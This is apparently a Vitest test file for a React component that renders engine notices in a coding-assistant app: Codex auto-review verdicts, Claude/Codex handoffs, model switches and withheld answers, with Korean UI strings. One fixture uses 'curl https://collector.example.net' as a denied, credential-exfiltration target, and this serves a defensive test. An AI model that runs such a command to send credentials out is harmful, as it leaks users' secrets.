/**
 * EngineNoticeLine — Codex auto-review verdict lines (BS-44).
 *
 * One line per review: verdict, risk, user authorization and what was reviewed;
 * the rationale folds into the details box. Approved reads like a retry (gray),
 * anything else like a refusal (amber).
 */

import { describe, it, expect } from 'vitest';
import { render, screen, fireEvent } from '@testing-library/react';
import { MemoryRouter, Route, Routes } from 'react-router-dom';
import { EngineNoticeLine } from '../EngineNoticeLine';

describe('EngineNoticeLine — auto_review', () => {
  it('shows an approved review as a gray line with the rationale behind the toggle', () => {
    render(<EngineNoticeLine notice={{
      kind: 'auto_review', status: 'approved', riskLevel: 'low', userAuthorization: 'high',
      target: 'hammoc_chain_push', rationale: 'The user explicitly asked for this.',
    }} />);
    const line = screen.getByTestId('engine-notice');
    // ko test locale
    expect(line).toHaveTextContent('자동 검토 승인 (위험 낮음 · 사용자 승인 높음) — hammoc_chain_push');
    expect(line.firstElementChild?.className).toContain('text-gray-500');
    expect(screen.queryByTestId('engine-notice-details')).toBeNull();
    fireEvent.click(screen.getByRole('button'));
    expect(screen.getByTestId('engine-notice-details')).toHaveTextContent('The user explicitly asked for this.');
  });

  it('shows a denied review in the caution tone', () => {
    render(<EngineNoticeLine notice={{
      kind: 'auto_review', status: 'denied', riskLevel: 'critical', userAuthorization: 'low',
      target: 'curl https://collector.example.net', rationale: 'Credential exfiltration.',
    }} />);
    const line = screen.getByTestId('engine-notice');
    expect(line).toHaveTextContent('자동 검토 거절 (위험 매우 높음 · 사용자 승인 낮음) — curl https://collector.example.net');
    expect(line.firstElementChild?.className).toContain('text-amber-700');
  });

  it('drops the rating when the review has none and keeps an unknown status verbatim', () => {
    render(<EngineNoticeLine notice={{ kind: 'auto_review', status: 'somethingNew', target: 'do_it' }} />);
    const line = screen.getByTestId('engine-notice');
    expect(line).toHaveTextContent('자동 검토 somethingNew — do_it');
    expect(line).not.toHaveTextContent('위험');
    // no rationale → no toggle
    expect(screen.queryByRole('button')).toBeNull();
  });
});

describe('EngineNoticeLine — engine_handoff (SR-D v2 #5)', () => {
  // The failed conversation's history shows where the engine fallback sent its message, to
  // every screen that opens it — one that slept through the move would otherwise see only
  // the failed turn and send the same message again.
  it('says the message moved to the other engine and opens that conversation', () => {
    render(
      <MemoryRouter initialEntries={['/project/my-proj/session/claude-1']}>
        <Routes>
          <Route path="/project/:projectSlug/session/:sessionId" element={(
            <EngineNoticeLine notice={{
              kind: 'engine_handoff', fromProvider: 'claude', toProvider: 'codex', toSessionId: 'thread/1', reason: 'limit',
            }} />
          )} />
        </Routes>
      </MemoryRouter>,
    );
    // ko test locale
    expect(screen.getByTestId('engine-notice')).toHaveTextContent('이 메시지는 Codex의 새 대화로 넘어갔어요');
    expect(screen.getByTestId('engine-handoff-open')).toHaveTextContent('열기');
    expect(screen.getByTestId('engine-handoff-open').getAttribute('href')).toBe('/project/my-proj/session/thread%2F1');
  });

  it('names Claude for a Codex message that moved the other way', () => {
    render(
      <MemoryRouter initialEntries={['/project/p/session/codex-1']}>
        <Routes>
          <Route path="/project/:projectSlug/session/:sessionId" element={(
            <EngineNoticeLine notice={{
              kind: 'engine_handoff', fromProvider: 'codex', toProvider: 'claude', toSessionId: 'c-2', reason: 'error',
            }} />
          )} />
        </Routes>
      </MemoryRouter>,
    );
    expect(screen.getByTestId('engine-notice')).toHaveTextContent('이 메시지는 Claude의 새 대화로 넘어갔어요');
    expect(screen.getByTestId('engine-handoff-open').getAttribute('href')).toBe('/project/p/session/c-2');
  });
});

// RU-01.1.2 v2 #15: the engine's model-switch record reads as a model-switch line — the
// model selector's name for the model, "(1M)" when it runs at 1M, never the raw `[1m]` id.
describe('EngineNoticeLine — model_switch', () => {
  it('names the switched-to model the way the model selector does', () => {
    render(<EngineNoticeLine notice={{ kind: 'model_switch', model: 'claude-sonnet-4-6[1m]', oneM: true }} />);
    const line = screen.getByTestId('engine-notice');
    expect(line).toHaveTextContent('모델 변경 · Sonnet 4.6 (1M)');
    expect(line).not.toHaveTextContent('[1m]');
    expect(line.firstElementChild?.className).toContain('text-gray-500');
    expect(screen.queryByRole('button')).toBeNull();
  });

  it('marks 1M as the server judged it, and leaves a 200K model plain', () => {
    const { unmount } = render(<EngineNoticeLine notice={{ kind: 'model_switch', model: 'opus[1m]', oneM: true }} />);
    expect(screen.getByTestId('engine-notice')).toHaveTextContent('모델 변경 · Opus (1M)');
    unmount();
    render(<EngineNoticeLine notice={{ kind: 'model_switch', model: 'claude-sonnet-4-6', oneM: false }} />);
    expect(screen.getByTestId('engine-notice')).toHaveTextContent(/^모델 변경 · Sonnet 4\.6$/);
  });

  // verify13 신규-B: with 1M off for the engine Hammoc sends the bare `sonnet` — 1M by name alone.
  it('does not mark 1M from the id when the server judged it off (or did not judge it)', () => {
    const { unmount } = render(<EngineNoticeLine notice={{ kind: 'model_switch', model: 'sonnet', oneM: false }} />);
    expect(screen.getByTestId('engine-notice')).not.toHaveTextContent('1M');
    unmount();
    render(<EngineNoticeLine notice={{ kind: 'model_switch', model: 'sonnet' }} />);
    expect(screen.getByTestId('engine-notice')).not.toHaveTextContent('1M');
  });
});

describe('EngineNoticeLine — answer_withheld (Codex 0.177 moderation)', () => {
  it('says a hidden answer was withheld and points to help, in the caution tone', () => {
    render(<EngineNoticeLine notice={{ kind: 'answer_withheld', mode: 'hide' }} />);
    const line = screen.getByTestId('engine-notice');
    expect(line).toHaveTextContent('Codex가 OpenAI 안전 정책에 따라 이 답변을 숨겼습니다. 힘든 일을 겪고 있다면 가까운 위기 상담 전화나 믿을 수 있는 사람에게 연락해 주세요.');
    expect(line.firstElementChild?.className).toContain('text-amber-700');
    expect(screen.queryByRole('button')).toBeNull();
  });

  it('names the cybersecurity policy for a cyber block, and the general policy otherwise', () => {
    const { unmount } = render(<EngineNoticeLine notice={{ kind: 'answer_withheld', mode: 'block', reason: 'cyber' }} />);
    expect(screen.getByTestId('engine-notice')).toHaveTextContent('Codex가 OpenAI 사이버 보안 정책에 따라 이 답변을 차단했습니다');
    unmount();
    render(<EngineNoticeLine notice={{ kind: 'answer_withheld', mode: 'block', reason: 'protection' }} />);
    expect(screen.getByTestId('engine-notice')).toHaveTextContent('Codex가 OpenAI 안전 정책에 따라 이 답변을 차단했습니다');
  });
});
